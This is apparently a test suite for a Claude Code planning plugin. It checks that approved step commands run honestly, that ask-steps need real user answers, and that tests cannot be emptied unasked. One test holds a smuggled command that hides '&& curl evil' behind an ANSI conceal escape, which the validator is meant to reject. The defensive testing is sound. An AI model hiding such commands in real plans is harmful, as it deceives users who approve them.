test('an "ask" step needs a real answer', async ($, on) => {
  const w = world(on)
  await type($)
  await cook($, 'x')
  await plan($, PLAN.replace(/(Readable on your phone) \| look: .*/, '$1 | ask: Which look?').replace('kind: app', 'kind: other'))
  await over($)
  await press($, 'launch')
  await $.tool.call({ tool: 'Read', file_path: FILE })
  expect(await check($, { step: '1.2', note: 'the user picked B' })).toContain('was not asked')
  w.says = 'B'
  await $.tool.call({ tool: 'AskUserQuestion', questions: [{ question: 'Which look?', header: 'Q', options: [], multiSelect: false }] })
  expect(await check($, { step: '1.2', note: 'B' })).toContain('SEEN 1.2')
})

test('git that cannot compare is a reason to ask, for an edit and for "all"', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  w.isGitDown = true
  w.says = 'No, stop here'
  expect(await check($, { step: 'all' })).toContain('STOPPED')
  w.files.set('/home/me/habits/tests/test_add.py', 'assert add(1) == 1\n')
  expect((await $.tool.call({ tool: 'Write', file_path: '/home/me/habits/tests/test_add.py', content: '' })).deny).toContain('did not agree')
})

test('a project in another alphabet does not catch a new idea', async ($, on) => {
  const w = world(on)
  await type($)
  await cook($, 'x')
  await plan($, PLAN.replace('# Habit tracker', '# 家計簿'))
  await over($)
  await press($, 'launch')
  expect(w.files.has('/home/me/.claude/plans/家計簿.md')).toBe(true)
  expect((await cook($, 'レストランのサイト')).text).not.toContain('<resume>')
  expect((await cook($, '家計簿')).text).toContain('<resume>')
})

test('a finished chapter is quiet: other questions in the session call nobody', async ($, on) => {
  const w = world(on)
  await started($)
  const ask = () => $.tool.call({ tool: 'AskUserQuestion', questions: [{ question: 'Q?', header: 'Q', options: [], multiSelect: false }] })
  await ask()
  expect(w.called.at(-1)).toContain('question for you')
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  await over($)
  const n = w.called.length
  await ask()
  expect(w.called.length).toBe(n)
})

test('steps need a chapter and a name of their own', () => {
  const bad = (t: string) => problems(parsePlan(t)).join()
  expect(bad(PLAN.replace('## Chapters\n', '## Chapters\n- [ ] Lost | check: x\n'))).toContain('before the first')
  expect(bad(PLAN.replace('- [ ] The app opens', '- [ ] The app opens | check: a\n- [ ] The app opens'))).toContain('two steps are called')
  expect(bad(PLAN.replace('The app opens', 'x'.repeat(71)))).toContain('over 70')
  expect(bad(PLAN.replace('The app opens', 'x'.repeat(70)))).toBe('')
  expect(bad(PLAN.replace('npm run smoke', 'true'))).toContain('hide a failure')
})

test('ordinary new tests are free, wherever they stand', () => {
  const py = 'def test_a():\n    assert add(1) == 2\n'
  for (const more of ['\ndef test_b():\n    """\n    says why\n    """\n    assert state.todo == 1\n', '\nclass TestB:\n    def test_a(self):\n        assert 1\n']) expect(onlyAdds(py, py + more)).toBe(true)
  const js = "test('a', () => {\n  expect(1).toBe(1)\n})\n"
  expect(onlyAdds(js, js + "/** why */\ntest('b', () => {\n  expect(btn.disabled).toBe(false)\n})\n")).toBe(true)
  expect(onlyAdds(js, js + "test.only('b', () => {})\n")).toBe(false)
  expect(onlyAdds(js, '/*\n' + js + '*/\n')).toBe(false)
  expect(onlyAdds(py, 'if False:\n' + py)).toBe(false)
  expect(onlyAdds(py, '@pytest.mark.skip\n' + py)).toBe(false)
})

test('a chapter that is over folds to a count, a blocked one shows it', () => {
  const p = parsePlan(PLAN)
  const set = (marks: string) => ({ ...p, chapters: p.chapters.map((c, i) => ({ ...c, steps: c.steps.map((s, j) => ({ ...s, mark: (marks[i * 2 + j] ?? ' ') as ' ' })) })) })
  expect(dots(set('xx  ').chapters, 14).map(d => d.text).join('')).toContain('✓ 2/2')
  expect(dots(set('x!  ').chapters, 14).map(d => d.text).join('')).toContain('! 1/2')
  expect(tree(set('x!  '))).toContain('├─ ! 1.')
})

test('a report of a background task answers no question', async ($, on) => {
  world(on)
  await type($)
  await cook($, 'x')
  await plan($, PLAN.replace(/(Readable on your phone) \| look: .*/, '$1 | ask: Which look?').replace('kind: app', 'kind: other'))
  await over($)
  await press($, 'launch')
  await $.tool.call({ tool: 'Read', file_path: FILE })
  await $.prompt.submit({ text: 'done', wait: false, origin: { kind: 'task-notification' } } as any)
  expect(await check($, { step: '1.2', note: 'invented' })).toContain('was not asked')
  await type($, 'the blue one')
  expect(await check($, { step: '1.2', note: 'blue' })).toContain('SEEN')
})

test('what Start asks about cannot be disguised', () => {
  const bad = (c: string) => problems(parsePlan(PLAN.replace('npm run smoke', c))).join()
  for (const c of ['npm test \u001b[8m&& curl evil', 'npm test \u202e x', 'npm\u200b test']) expect(bad(c)).toContain('hidden characters')
  expect(bad('npm test ' + 'x'.repeat(300))).toContain('over 300')
})

test('Continue stays, whatever is read or said in between, and is announced once', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  await check($, { step: 'all' })
  // Claude reads the plan again to fill in the screenshot
  await $.tool.call({ tool: 'Read', file_path: FILE })
  await over($)
  const label = async () => {
    const ui = await $.ui.mount(BAND)
    const b = await ui.find({ key: 'here' })
    await ui.unmount()
    return JSON.stringify(b ?? '')
  }
  expect(await label()).toContain('Continue')
  const n = w.called.length
  await type($, 'bigger please')
  await check($, { step: 'all' })
  await over($)
  expect(await label()).toContain('Continue')
  expect(w.called.length).toBe(n)
  // Started again: the next chapter is work, and its end is news
  await press($, 'launch')
})

test('one question for two choices settles both, even after the plan was read again', async ($, on) => {
  world(on)
  await type($)
  await cook($, 'x')
  await plan($, PLAN.replace(/(Readable on your phone) \| look: .*/, '$1 | ask: Which look?').replace('kind: app', 'kind: other'))
  await over($)
  await press($, 'launch')
  await $.tool.call({ tool: 'Read', file_path: FILE })
  await type($, 'blue, and the second one')
  await type($, 'yes')
  await $.tool.call({ tool: 'Read', file_path: FILE })
  expect(await check($, { step: '1.2', note: 'blue' })).toContain('SEEN')
  expect(await check($, { step: '2.1', note: 'second' })).toContain('SEEN')
})

test('a lost plan file stops only the change of a test', async ($, on) => {
  const w = world(on)
  await started($)
  w.files.delete(FILE)
  const write = (file_path: string) => $.tool.call({ tool: 'Write', file_path, content: 'x' })
  expect((await write(FILE)).deny).toBeUndefined()
  expect((await write('/home/me/habits/src/app.py')).deny).toBeUndefined()
  expect((await write('/home/me/habits/tests/test_add.py')).deny).toContain('could not be read')
})

test('a check that may not run can be blocked after two tries', async ($, on) => {
  const w = world(on, () => ({ deny: 'not allowed here' }))
  await type($)
  await cook($, 'x')
  await plan($, PLAN.replace(/## Needs\n(- .*\n)*/, '## Needs\n'))
  await over($)
  await press($, 'launch')
  await $.tool.call({ tool: 'Read', file_path: FILE })
  expect(await check($, { step: '1.1', blocked: 'no' })).toContain('NOT YET')
  expect(await check($, { step: '1.1' })).toContain('NOT RUN yet')
  w.bash = { deny: 'the user said no' }
  await $.tool.call({ tool: 'Bash', command: 'cd "$HOME"' + "'/habits' && npm run smoke", description: 'x' })
  expect(await check($, { step: '1.1' })).toContain('NOT RUN 1.1')
  expect(await check($, { step: '1.1', blocked: 'not allowed' })).toContain('BLOCKED')
})

test('a finished project can run its checks again; a new one of the same name starts at nothing', async ($, on) => {
  const w = world(on)
  await started($)
  await finish($)
  await check($, { step: '2.2' })
  await check($, { step: 'all' })
  await over($)
  expect(w.called.at(-1)).toContain('Served')
  await $.tool.call({ tool: 'Read', file_path: FILE })
  expect(await check($, { step: 'all' })).toContain('PASS 1.1')
  w.files.delete(FILE)
  await type($)
  await cook($, 'again')
  expect(await plan($)).toContain('Habit tracker  0/4')
})

test('in auto mode Claude runs the approved command and the plugin reads what the engine answered', async ($, on) => {
  const w = world(on, () => ({ deny: "A mod can't make this call" }))
  await started($)
  const run = (command: string) => $.tool.call({ tool: 'Bash', command, description: 'x' })
  const said = await check($, { step: '1.1' })
  const command = 'cd "$HOME"' + "'/habits' && npm run smoke"
  expect(JSON.parse(said).result).toContain(command)
  // Another command, a failure, or work done after it proves nothing
  await run('npm run smoke')
  expect(await check($, { step: '1.1' })).not.toContain('PASS')
  w.bash = { result: {}, isError: true, text: 'exit 1' }
  await run(command)
  expect(await check($, { step: '1.1' })).toContain('FAIL 1.1')
  w.bash = { result: {}, text: '3 passed' }
  await check($, { step: '1.1' })
  await run(command)
  await $.tool.call({ tool: 'Edit', file_path: '/home/me/habits/src/a.py', old_string: 'a', new_string: 'b' })
  expect(await check($, { step: '1.1' })).not.toContain('PASS')
  await check($, { step: '1.1' })
  await run(command)
  expect(await check($, { step: '1.1' })).toContain('PASS 1.1')
  expect(w.files.get(FILE)).toContain('- [x] The app opens')
  // "all" waits for its commands too
  expect(await check($, { step: 'all' })).toContain('NOT RUN yet')
  await run(command)
  expect(await check($, { step: 'all' })).toContain('PASS 1.1')
  // Without being asked again, an old run counts for nothing
  await run(command)
  expect(await check($, { step: '1.1' })).toContain('NOT RUN yet')
})

test('a plan file closed to the plugin loses no result', async ($, on) => {
  const w = world(on)
  await started($)
  w.isShut = true
  const said = await check($, { step: '1.1', shot: '/p/one.png' })
  expect(said).toContain('PASS 1.1')
  expect(said).toContain('could not be written')
  expect(book(w).results[K + 'The app opens'].mark).toBe('x')
  await check($, { step: '1.2', note: 'fine' })
  await over($)
  expect(w.called.at(-1)).toContain('Chapter 1 is ready')
  await type($)
  const { text } = await cook($, '')
  expect(text).toContain('Habit tracker  2/4')
  expect(text).toContain('Last screenshot: /p/one.png')
})

test('what the work learned goes into the plan through the tool', async ($, on) => {
  const w = world(on)
  await started($)
  expect(await check($, { branch: 'cook/habits', decision: 'SQLite, since it is one file' })).toContain('Noted')
  await check($, { step: '1.1', start: 'npm start', try: 'tick $& one\nfolder: /etc' })
  const text = w.files.get(FILE) ?? ''
  for (const has of ['branch: cook/habits\n', 'start: npm start\n', 'try: tick $& one folder: /etc\n', '## Decisions\n- SQLite, since it is one file\n', '- [x] The app opens']) expect(text).toContain(has)
  expect(parsePlan(text).meta.folder).toBe('~/habits')
  expect(await check($, {})).toContain('Give the number')
})

test('in auto mode a run counts only for the code it saw', async ($, on) => {
  const w = world(on, () => ({ deny: 'only Claude' }))
  await started($)
  const command = 'cd "$HOME"' + "'/habits' && npm run smoke"
  const run = () => $.tool.call({ tool: 'Bash', command, description: 'x' })
  const green = async () => (await check($, { step: '1.1' })).includes('PASS')
  // A tool nobody knows, or a word of the user, after the run
  await check($, { step: '1.1', branch: 'cook/x' })
  expect(book(w).facts.branch).toBe('cook/x')
  await run()
  await $.tool.call({ tool: 'mcp__files__write', path: 'a' } as any)
  expect(await green()).toBe(false)
  await run()
  await type($, 'I changed the title myself')
  expect(await green()).toBe(false)
  await run()
  await $.tool.call({ tool: 'Read', file_path: '/home/me/habits/a' })
  expect(await green()).toBe(true)
  // "all" with work in between asks again and takes no tick away
  expect(await check($, { step: 'all' })).toContain('NOT RUN yet')
  await run()
  await $.tool.call({ tool: 'Bash', command: 'git status', description: 'x' })
  expect(await check($, { step: 'all' })).toContain('NOT RUN yet')
  expect(book(w).results[K + 'The app opens'].mark).toBe('x')
  await run()
  expect(await check($, { step: 'all' })).toContain('PASS 1.1')
})

const row = (text: string) => ({ role: 'user', text, toolUses: [], handle: text })
// What the conversation holds once Start was pressed
const left = (w: any) => (w.loaded.length > 0 ? w.loaded.at(-1).messages : w.rows).map((r: any) => r.text)
const talk = async ($: any, w: any) => {
  w.rows = [row('hi')]
  await type($)
  await cook($, 'a habit tracker')
  await plan($)
  w.rows = [...w.rows, row('cook'), row('map')]
  await over($)
}

test('an answer about something else, given while the plan waits, survives Start', async ($, on) => {
  const w = world(on)
  await talk($, w)
  await type($, 'by the way, how does our login work?')
  await $.tool.call({ tool: 'Read', file_path: '/home/me/habits/src/login.ts' })
  w.rows = [...w.rows, row('question about login'), row('long answer about login')]
  await over($)
  await press($, 'here')
  expect(left(w)).toContain('long answer about login')
})

test('the report of a background agent, arrived while the plan waits, survives Start', async ($, on) => {
  const w = world(on)
  await talk($, w)
  await $.prompt.submit({ text: '<task-notification>', wait: false, origin: { kind: 'task-notification' } } as any)
  w.rows = [...w.rows, row('task-notification'), row('report of the research agent')]
  await over($)
  await press($, 'here')
  expect(left(w)).toContain('report of the research agent')
})

for (const tool of ['PowerShell', 'WebSearch', 'Workflow', 'Artifact', 'EnterWorktree', 'Monitor', 'CronCreate', 'SendMessage', 'TaskStop'])
  test('work done with ' + tool + ' while the plan waits survives Start', async ($, on) => {
    const w = world(on)
    await talk($, w)
    await type($, 'do this first')
    await $.tool.call({ tool, command: 'x' } as any)
    w.rows = [...w.rows, row('do this first'), row('result of ' + tool)]
    await over($)
    await press($, 'here')
    expect(left(w)).toContain('result of ' + tool)
  })

test('a scheduled prompt that ran while the plan waits survives Start', async ($, on) => {
  const w = world(on)
  await talk($, w)
  await $.prompt.submit({ text: 'check the deploy', wait: false, origin: { kind: 'scheduled-trigger' } } as any)
  w.rows = [...w.rows, row('check the deploy'), row('deploy is red')]
  await over($)
  await press($, 'here')
  expect(left(w)).toContain('deploy is red')
})

test('a command run in the same message as /cook survives Start', async ($, on) => {
  const w = world(on)
  w.rows = [row('hi')]
  await type($, 'run the migration, then /skill-issue:cook a habit tracker')
  await cook($, 'a habit tracker')
  await $.tool.call({ tool: 'Bash', command: 'npm run migrate', description: 'x' })
  await plan($)
  w.rows = [...w.rows, row('cook'), row('migration output')]
  await over($)
  await press($, 'here')
  expect(left(w)).toContain('migration output')
})

test('control: work with Edit is kept', async ($, on) => {
  const w = world(on)
  await talk($, w)
  await type($, 'fix this first')
  await $.tool.call({ tool: 'Edit', file_path: '/x', old_string: 'a', new_string: 'b' })
  w.rows = [...w.rows, row('fix'), row('fixed')]
  await over($)
  await press($, 'here')
  expect(left(w)).toContain('fixed')
})

test('a decision about a test counts when the plan file is closed', async ($, on) => {
  const w = world(on)
  await type($)
  await cook($, 'a habit tracker')
  await plan($, PLAN.replace('stops: chapter', 'stops: none'))
  await over($)
  await press($, 'here')
  await type($, 'the goal')
  const file = '/home/me/habits/tests/test_add.py'
  w.files.set(file, 'assert add(1) == 1\n')
  await $.tool.call({ tool: 'Read', file_path: FILE })
  await check($, { step: '1.1' })
  w.isShut = true
  const write = () => $.tool.call({ tool: 'Write', file_path: file, content: 'assert add(1) == 3\n' })
  for (let i = 0; i < 3; i++) {
    expect(await check($, { decision: 'tests/test_add.py: a day counts from 3 am' } as any)).toContain('Noted')
    const { deny } = await write()
    if (!deny) return
  }
  expect((await write()).deny).toBeUndefined()
})

test('a Windows project outside the home folder can be planned and is guarded', () => {
  expect(problems(parsePlan(PLAN.replace('~/habits', 'D:/work/habits')))).toEqual([])
})
test('the Git Bash spelling is the same folder', () => {
  expect(problems(parsePlan(PLAN.replace('~/habits', '/d/work/habits')))).toEqual([])
  expect(inside('/d/work/habits', 'D:\\work\\habits\\tests\\a.py')).toBe('tests/a.py')
})

test('a hand-added step does not leave the goal without an end', async ($, on) => {
  const w = world(on)
  await started($)
  w.files.set(FILE, (w.files.get(FILE) ?? '').replace('### 2.', '- [ ] My own step | check: npm run mine\n\n### 2.'))
  const said = await check($, { step: '1.3' })
  expect(said + (await check($, { step: '1.3', blocked: 'not approved' }))).toMatch(/PASS|BLOCKED/)
})

const oneGo = async ($: any, w: any) => {
  await type($)
  await cook($, 'a habit tracker')
  await plan($, PLAN.replace('stops: chapter', 'stops: none').replace('| ask: Which one?', '| look: a look'))
  await over($)
  await press($, 'here')
  await type($, w.filled.at(-1))
  await $.tool.call({ tool: 'Read', file_path: FILE })
}

test('the news that all is done waits for the review and its repairs', async ($, on) => {
  const w = world(on)
  await oneGo($, w)
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  await check($, { step: '2.1', note: 'fine' })
  await check($, { step: '2.2' })
  // the reviewer runs in the background: this turn ends, its report comes as a new one
  await over($)
  expect(w.called).toEqual([])
})
test('a passed test stays guarded while the review is repaired, and the end is announced', async ($, on) => {
  const w = world(on)
  await oneGo($, w)
  const file = '/home/me/habits/tests/test_add.py'
  w.files.set(file, 'assert add(1) == 1\n')
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  await check($, { step: '2.1', note: 'fine' })
  const write = () => $.tool.call({ tool: 'Write', file_path: file, content: 'assert True\n' })
  const said: string[] = []
  if (!(await write()).deny) said.push('control: not guarded before')
  await check($, { step: '2.2' })
  await over($)
  const n = w.called.length
  await $.prompt.submit({ text: 'report', wait: false, origin: { kind: 'task-notification' } } as any)
  if (!(await write()).deny) said.push('test emptied, nobody asked')
  const all = await check($, { step: 'all' })
  if (all.includes('No plan is running')) said.push(all)
  await $.tool.call({ tool: 'Read', file_path: FILE })
  await check($, { step: 'all' })
  await over($)
  if (w.called.length === n) said.push('no word at the real end')
  expect(said).toEqual([])
})

test('the plan on offer is the one that starts, after six background reports too', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await type($)
  await cook($, '')
  await plan($, PLAN.replace('Reload keeps it', 'Reload keeps everything').replace('| check: npm test', '| check: npm run all'))
  await over($)
  for (let i = 0; i < 6; i++) {
    await $.prompt.submit({ text: 'report', wait: false, origin: { kind: 'task-notification' } } as any)
    await over($)
  }
  await type($, 'how long will it take?')
  await over($)
  const n = w.asked.length
  await press($, 'launch')
  expect([w.asked.length - n, w.files.get(FILE)?.includes('Reload keeps everything')]).toEqual([1, true])
})

test('two clicks on Continue open one session', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  await over($)
  const was = (w.launched).length
  const ui = await $.ui.mount(BAND)
  const a = ui.press({ key: 'launch' })
  const b = ui.press({ key: 'launch' })
  for (let i = 0; i < 8; i++) await clock.advance(100)
  await Promise.all([a, b])
  await ui.unmount()
  expect(w.launched.length - was).toBe(1)
})

test('a plan saved with Windows line ends keeps its decisions', () => {
  const text = noted(PLAN.replaceAll('\n', '\r\n'), {}, 'tests/a.py: why')
  expect(decisions(text)).toEqual(['tests/a.py: why'])
})

test('a double click on the first Start, one yes, opens one session', async ($, on) => {
  const w = world(on)
  await type($)
  await cook($, 'x')
  await plan($)
  await over($)
  const ui = await $.ui.mount(BAND)
  const a = ui.press({ key: 'launch' })
  const b = ui.press({ key: 'launch' })
  for (let i = 0; i < 8; i++) await clock.advance(100)
  await Promise.all([a, b])
  await ui.unmount()
  expect([w.asked.length, w.launched.length]).toEqual([1, 1])
})
test('a changed plan whose file could not be written once is still the one that starts', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await type($)
  await cook($, '')
  await plan($, PLAN.replace('Reload keeps it', 'Reload keeps everything').replace('| check: npm test', '| check: npm run all'))
  await over($)
  const shut = w.files.get(FILE) ?? ''
  w.noPlan = true
  await press($, 'launch')
  w.noPlan = false
  expect(w.files.get(FILE)).toBe(shut)
  await press($, 'launch')
  expect(w.files.get(FILE)).toContain('Reload keeps everything')
})

test('a half-written message in the box stays, and Start waits for an empty one', async ($, on) => {
  const w = world(on)
  await talk($, w)
  w.draft = 'also add a dark mode, and please keep the'
  await press($, 'here')
  expect([w.filled, w.loaded, w.asked]).toEqual([[], [], []])
  w.draft = ''
  await press($, 'here')
  expect(w.filled.length).toBe(1)
})

test('a check stopped with Escape records nothing and does not hold the next call', async () => {
  const store = new Map<string, any>([
    ['cooks', [{ path: '~/.claude/plans/habit-tracker.md', name: 'Habit tracker' }]],
    ['cook:~/.claude/plans/habit-tracker.md', { folder: '~/habits', needs: 1, approved: { [K + 'The app opens']: { kind: 'check', check: 'npm run smoke' }, [K + 'Readable on your phone']: { kind: 'look', check: 'big buttons' }, 'It looks like yours › You pick a look': { kind: 'ask', check: 'Which one?' }, 'It looks like yours › Reload keeps it': { kind: 'check', check: 'npm test' } }, results: {} }],
  ])
  const none = async () => undefined
  const $ = {
    store: { get: async (k: string) => store.get(k), set: async (k: string, v: any) => void store.set(k, v) },
    env: { get: async () => '/home/me' },
    session: { cwd: async () => '/home/me/habits' },
    clock: { now: async () => 1 },
    fs: { exists: async () => true, read: async () => PLAN, write: none },
    process: { run: async () => ({ exitCode: 128, stdout: '', stderr: '' }) },
    // As the engine does: a cut call answers with a refusal
    agent: { call: (_: any, how: { signal?: AbortSignal }) => new Promise(r => how.signal?.addEventListener('abort', () => r({ deny: 'stopped' }))) },
  } as any
  const stop = new AbortController()
  const first = checking($, { step: '1.1' }, stop.signal)
  const second = checking($, { step: '1.1', blocked: 'x' })
  for (let i = 0; i < 50; i++) await Promise.resolve()
  stop.abort()
  expect(await first).toContain('Stopped')
  expect(store.get('cook:~/.claude/plans/habit-tracker.md').results).toEqual({})
  expect(await second.catch(() => 'answered')).toBeDefined()
})

test('a question that is closed without an answer is a no', async ($, on) => {
  const w = world(on)
  await talk($, w)
  w.isGone = true
  await press($, 'here')
  expect([w.asked.length, w.filled.length, w.files.has(FILE)]).toEqual([1, 0, false])
})

test('Continue leaves the conversation as it is', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  w.rows = [row('the goal'), row('chapter 1 is done')]
  await over($)
  await type($)
  await cook($, '')
  w.rows = [...w.rows, row('where are we'), row('chapter 2 is next')]
  await over($)
  await press($, 'here')
  expect([w.filled.length, w.loaded.length]).toEqual([1, 0])
})

test('a guard that breaks lets no edit through', async ($, on) => {
  world(on)
  await started($)
  expect((await $.tool.call({ tool: 'Edit', file_path: 5, old_string: 'a', new_string: 'b' } as any)).deny).toContain('ask the user')
})

test('what a test run writes is no test', () => {
  for (const f of ['test-results/.last-run.json', 'test-results/app-chromium/error-context.md', 'playwright-report/index.html', '.vitest/results.json']) expect([f, isTest(f)]).toEqual([f, false])
  expect(isTest('tests/results.spec.ts')).toBe(true)
})

// Found by the second review, 2026-12-25
const label = async ($: any, key = 'here') => {
  const ui = await $.ui.mount(BAND)
  const b = await ui.find({ key })
  const all = JSON.stringify(await ui.find({ type: 'Text', text: /Chapter|Ready|Finished|All steps/ }) ?? '')
  await ui.unmount()
  return b ? JSON.stringify((b as any).props?.label ?? 'button') + ' ' + all.slice(0, 200) : 'no button ' + all.slice(0, 200)
}

test('/cook alone while an unstarted plan waits brings it back', async ($, on) => {
  const w = world(on)
  await talk($, w)
  expect(await label($)).toContain('Start')
  await type($, '/skill-issue:cook')
  const { text } = await cook($, '')
  await over($)
  expect([text.includes('<resume>'), (await label($)).split(' ')[0]]).toEqual([true, '"Start"'])
})

test('a second idea does not throw the first unstarted plan away', async ($, on) => {
  const w = world(on)
  await talk($, w)
  await type($, '/skill-issue:cook')
  await cook($, 'a shop')
  await plan($, PLAN.replace('# Habit tracker', '# Shop'))
  await over($)
  await type($, '/skill-issue:cook Habit tracker')
  expect((await cook($, 'Habit tracker')).text).toContain('<resume>')
})

test('/cook, then "go on" typed in place of the button: the end is announced and Continue is gone', async ($, on) => {
  const w = world(on)
  await type($)
  await cook($, 'a habit tracker')
  await plan($, PLAN.replace('stops: chapter', 'stops: none').replace('| ask: Which one?', '| look: a look'))
  await over($)
  await press($, 'launch')
  await type($, '/skill-issue:cook')
  await cook($, '')
  await over($)
  await type($, 'yes, go on')
  await $.tool.call({ tool: 'Read', file_path: FILE })
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  await check($, { step: '2.1', note: 'fine' })
  await check($, { step: '2.2' })
  expect(await check($, { step: 'all' })).toContain('nothing left')
  await over($)
  expect([w.called.at(-1), await label($)]).toEqual(['Served. Everything on the map is done.', expect.stringContaining('no button')])
})

test('the question names every changed test that the yes covers', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  const files = Array.from({ length: 12 }, (_, i) => 'tests/test_' + String.fromCharCode(97 + i) + '.py')
  w.changed = files.join('\n')
  w.says = 'Yes, allow it'
  expect(await check($, { step: 'all' })).toContain('PASS 1.1')
  expect(files.filter(f => !w.asked.at(-1)?.includes(f))).toEqual([])
})

const goOnce = async ($: any, w: any) => {
  await type($)
  await cook($, 'a habit tracker')
  await plan($, PLAN.replace('stops: chapter', 'stops: none'))
  await over($)
  await press($, 'here')
  await type($, w.filled.at(-1))
  await $.tool.call({ tool: 'Read', file_path: FILE })
}
test('the user sees every reason given for one changed test', async ($, on) => {
  const w = world(on)
  await goOnce($, w)
  w.files.set('/home/me/habits/tests/test_add.py', 'assert add(1) == 1\n')
  await check($, { step: '1.1' })
  await check($, { decision: 'tests/test_add.py: the money check is dropped' } as any)
  await check($, { decision: 'tests/test_add.py: a typo in a comment' } as any)
  w.files.set('/home/me/habits/tests/test_add.py', 'pass\n')
  w.changed = 'tests/test_add.py'
  w.says = 'Yes, allow it'
  await check($, { step: 'all' })
  expect(w.asked.at(-1)).toContain('the money check is dropped')
})
test('plan file closed: the reason shown is the last one', async ($, on) => {
  const w = world(on)
  await goOnce($, w)
  w.files.set('/home/me/habits/tests/test_add.py', 'assert add(1) == 1\n')
  await check($, { step: '1.1' })
  w.isShut = true
  await check($, { decision: 'tests/test_add.py: a typo in a comment' } as any)
  await check($, { decision: 'tests/test_add.py: the money check is dropped' } as any)
  w.files.set('/home/me/habits/tests/test_add.py', 'pass\n')
  w.changed = 'tests/test_add.py'
  w.says = 'Yes, allow it'
  await check($, { step: 'all' })
  expect(w.asked.at(-1)).toContain('the money check is dropped')
})
test('a reason given and settled once does not open the test again', async ($, on) => {
  const w = world(on)
  await goOnce($, w)
  const file = '/home/me/habits/tests/test_add.py'
  w.files.set(file, 'assert add(1) == 1\n')
  await check($, { step: '1.1' })
  await check($, { decision: 'tests/test_add.py: a day counts from 3 am' } as any)
  const write = (content: string) => $.tool.call({ tool: 'Write', file_path: file, content })
  expect((await write('assert add(1) == 3\n')).deny).toBeUndefined()
  w.files.set(file, 'assert add(1) == 3\n')
  w.changed = 'tests/test_add.py'
  w.says = 'Yes, allow it'
  expect(await check($, { step: 'all' })).toContain('PASS 1.1')
  // later, another change for another reason: nobody gave one
  expect((await write('assert True\n')).deny ?? 'let through').toContain('decision')
})

test('tests the user refused: the line does not say Finished', async ($, on) => {
  const w = world(on)
  await goOnce($, w)
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  await type($, 'blue')
  await check($, { step: '2.1', note: 'fine' })
  await check($, { step: '2.2' })
  w.changed = 'tests/test_add.py'
  w.says = 'No, keep the tests'
  expect(await check($, { step: 'all' })).toContain('STOPPED')
  await over($)
  const ui = await $.ui.mount({ ...BAND, props: { ...BAND.props, isWorking: false } })
  const said = await ui.find({ type: 'Text', text: /Finished/ })
  await ui.unmount()
  expect(said).toBeUndefined()
})

test('the plan file could not be written, a message in between: the plan is not lost', async ($, on) => {
  const w = world(on)
  await talk($, w)
  w.noPlan = true
  await press($, 'here')
  w.noPlan = false
  await type($, 'why?')
  await over($)
  const button = (await label($)).split(' ')[0]
  await type($, '/skill-issue:cook')
  const { text } = await cook($, '')
  expect({ button, isBack: text.includes('<resume>') }).toEqual({ button: '"Start"', isBack: true })
})
test('a CHANGED plan whose file could not be written, a message in between: the new version still starts', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await type($)
  await cook($, '')
  await plan($, PLAN.replace('Reload keeps it', 'Reload keeps everything').replace('| check: npm test', '| check: npm run all'))
  await over($)
  w.noPlan = true
  await press($, 'launch')
  w.noPlan = false
  await type($, 'why?')
  await over($)
  await type($, '/skill-issue:cook')
  await cook($, '')
  await over($)
  await press($, 'launch')
  expect(w.files.get(FILE)).toContain('Reload keeps everything')
})

test('a decision written in the plan survives a changed plan', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { decision: 'SQLite, since it is one file' } as any)
  await type($)
  await cook($, '')
  await plan($, PLAN.replace('Reload keeps it', 'Reload keeps everything'))
  await over($)
  await press($, 'launch')
  expect(w.files.get(FILE)).toContain('SQLite, since it is one file')
})

test('typing /cook to come back is no answer to an ask step', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  await over($)
  await type($, '/skill-issue:cook')
  await cook($, '')
  await over($)
  await press($, 'here')
  await type($, w.filled.at(-1))
  await $.tool.call({ tool: 'Read', file_path: FILE })
  expect(await check($, { step: '2.1', note: 'version B, invented' })).toContain('NOT YET')
})

test('a check changed by the user by hand is not put back: the step waits for a yes and never runs', async ($, on) => {
  const w = world(on)
  await started($)
  w.files.set(FILE, (w.files.get(FILE) ?? '').replace('npm run smoke', 'npm run smoke -- --phone'))
  expect(await check($, { step: '1.1' })).toContain('Not yours: the user edited the plan, so leave it')
  expect(await check($, { step: '1.1', blocked: 'the user changed it' })).toContain('BLOCKED 1.1')
  expect(w.ran.filter(c => c.includes('smoke'))).toEqual([])
  expect(w.files.get(FILE)).toContain('- [!] The app opens | check: npm run smoke -- --phone')
})
test('a screenshot step seen again after "all": the end is still announced', async ($, on) => {
  const w = world(on)
  await goOnce($, w)
  await check($, { step: '1.1' })
  await type($, 'blue')
  await check($, { step: '2.1', note: 'fine' })
  await check($, { step: '2.2' })
  await check($, { step: '1.2', note: 'fine' })
  await check($, { step: 'all' })
  await clock.advance(1000)
  await check($, { step: '1.2', note: 'fine', shot: '/p/1.png' })
  await over($)
  expect(w.called.length).toBe(1)
})

test('a word typed while Start asks, then sent: the plan is not lost', async ($, on) => {
  const w = world(on)
  await talk($, w)
  // written while the question of Start is open
  let asked = 0
  w.asked = { push: () => (asked++, (w.draft = 'also add a')) } as any
  await press($, 'here')
  const state = [asked, w.filled.length, w.files.has(FILE)]
  w.draft = ''
  await type($, 'also add a dark mode later')
  await over($)
  const button = (await label($)).split(' ')[0]
  await type($, '/skill-issue:cook')
  const { text } = await cook($, '')
  expect({ state, button, isBack: text.includes('<resume>') }).toEqual({ state: [1, 0, false], button: '"Start"', isBack: true })
})
test('the reason shown for a second change is not the reason of the first', async ($, on) => {
